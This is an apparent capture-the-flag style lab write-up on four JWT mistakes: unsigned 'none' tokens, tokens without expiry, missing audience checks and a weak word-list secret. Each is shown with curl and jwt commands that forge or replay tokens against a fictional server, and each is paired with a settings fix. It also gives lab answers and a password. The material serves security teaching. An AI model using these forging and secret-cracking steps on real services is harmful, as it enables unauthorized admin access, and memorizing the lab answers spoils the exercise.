# Four mistakes with JWT

The format is good, but the settings are not. A token without a signature, a secret from a word list, a token without an end, and one from the canteen, they all open the gate of our ships. Try each of them on our own test server, and close it.

[Open the lab](https://shellschool.net/tracks/foundations/#/m/15-cookies/10-jwt-mistakes) | [All write-ups](../README.md)

> Everything here is simulated and fictional. Use these skills only on systems you own or have written permission to test.

## The trace, and the first mistake

### 1. In `/var/log/fleet/app.log`, `admin-list` means: somebody has read the list of all users. Jason is no admin. From which address did it happen?

Begin with the complaint. The program writes one line for each important step. You look for a line in which the name and the action do not belong together.

- `grep admin-list /var/log/fleet/app.log`
- Three lines are from the admin Paige or from Jason. Which address stands in the line of Jason?

**Answer:** `203.0.113.77`

### 2. First mistake. In the Token Lens, make a token with the algorithm **none** and the role `admin`. It has no signature at all. Open `/admin/users` with it

You choose the method of the signature yourself, and you choose none. The service reads in your token that nothing has to be checked, and believes it. This is our own test service, and you have permission.

- `curl -H "Authorization: Bearer $T" https://fleet.harbourline.lab/admin/users`

### 3. Close it: in `/srv/fleet/settings.py`, allow only `HS256`. Restart the service `fleet`, and send the same token again. Now it is refused

Never let the token decide how it is checked. The service gets a list of the methods that it allows. Everything else is thrown away, before anybody looks at the claims.

```
sudo sed -i 's/^JWT_ALGORITHMS = \[[^]]*\]/JWT_ALGORITHMS = ["HS256"]/' /srv/fleet/settings.py
sudo systemctl restart fleet
curl -s -H "Authorization: Bearer $T" https://fleet.harbourline.lab/admin/users
```

## Too old, and for somebody else

### 4. Second mistake. Somebody found a token of Jason in an old support ticket. It is in `~/jason-token.txt`, and it is more than a year old. Ask for `/me` with it

Last year, Jason sent this token to the support, because something did not work. Nobody has thought of it since. Look at its claims first, then use it.

```
jwt decode --date $(cat jason-token.txt)
curl -s -H "Authorization: Bearer $(cat jason-token.txt)" https://fleet.harbourline.lab/me
```

### 5. Close it: tokens without `exp` must be refused. Prove it with the token of Jason

The service checks the end only if there is one. That is half a check. Turn it round: no end, no entry.

```
sudo sed -i 's/^JWT_REQUIRE_EXP.*/JWT_REQUIRE_EXP = True/' /srv/fleet/settings.py
sudo systemctl restart fleet
curl -s -H "Authorization: Bearer $(cat jason-token.txt)" https://fleet.harbourline.lab/me
```

### 6. Third mistake. Mary is the admin of the canteen. Get her token from `https://canteen.harbourline.lab/login`, and open `/admin/users` of the **fleet** with it

This token is not forged. It is new, it has an end, and the signature is genuine. It only comes from another door. In the canteen, Mary may change the menu. See what she may do with the ships.

```
C=$(curl -s --json '{"user":"mary","password":"Lantern-Quay-7"}' https://canteen.harbourline.lab/login | grep access_token | cut -d'"' -f4)
curl -s -H "Authorization: Bearer $C" https://fleet.harbourline.lab/admin/users
```

### 7. Close it: the fleet accepts only tokens that are meant for `fleet`. Prove it with the token of the canteen

The token says honestly for whom it is meant. The fleet only has to read it. Decode it once more, and look at `aud`. Then tell the fleet its own name.

```
sudo sed -i 's/^JWT_AUDIENCE = None/JWT_AUDIENCE = "fleet"/' /srv/fleet/settings.py
sudo systemctl restart fleet
curl -s -H "Authorization: Bearer $C" https://fleet.harbourline.lab/admin/users
```

## The secret

### 8. Fourth mistake. Get a normal token of Mary, and try the words of `~/common-words.txt` as the secret. Which one fits?

Three doors are closed. The last one is the worst, because nobody can see that you are working on it. You need one normal token, a list of words, and a second of time. The server hears nothing.

- First a real token of Mary: `T=$(curl -s --json '{"user":"mary","password":"Lantern-Quay-7"}' https://fleet.harbourline.lab/login | grep access_token | cut -d'"' -f4)`
- `jwt decode --secret WORD $T` succeeds only with the right word. The lesson has a loop for the whole list.

**Answer:** `anchor`

### 9. Now you can sign. Make a good-looking token with the role `admin`, and open `/admin/users`. All your repairs do not help

Now every check is on, and none of them helps. Your token has a good method, an end, the right audience and a genuine signature. The service cannot know that it did not make it.

```
F=$(jwt encode --secret anchor -P sub=mary -P role=admin -a fleet -e=+15m)
curl -s -H "Authorization: Bearer $F" https://fleet.harbourline.lab/admin/users
```

### 10. Close it: put a **random** secret of 32 bytes into the settings, and restart. `openssl rand -hex 32` makes one

A secret for a machine does not have to be nice for people. Nobody has to remember it. So take 32 random bytes, written as 64 hex signs.

```
N=$(openssl rand -hex 32)
sudo sed -i "s/^JWT_SECRET.*/JWT_SECRET = \"$N\"/" /srv/fleet/settings.py
sudo systemctl restart fleet
```

### 11. Send your forged token once more. The new secret has made all old tokens worthless, the good ones, too

See what the change does to the tokens that are already out there. Yours is only a few minutes old and not expired, but it was signed with the old word. The tokens of all honest users have the same fate.

```
curl -s -H "Authorization: Bearer $F" https://fleet.harbourline.lab/admin/users
```

## One more leak

### 12. One more leak. A script wrote a whole token into the address, and so it stands in `/var/log/nginx/fleet.access.log`. Decode it: whose token was it?

The settings are good now. But tokens can still be lost by carelessness. A report script used the address instead of the header, and web servers write down every address. This token was valid for three months.

- `grep token= /var/log/nginx/fleet.access.log`
- Copy the token, everything behind `token=` up to the next space, and decode it with `jwt decode`.

**Answer:** `paige`
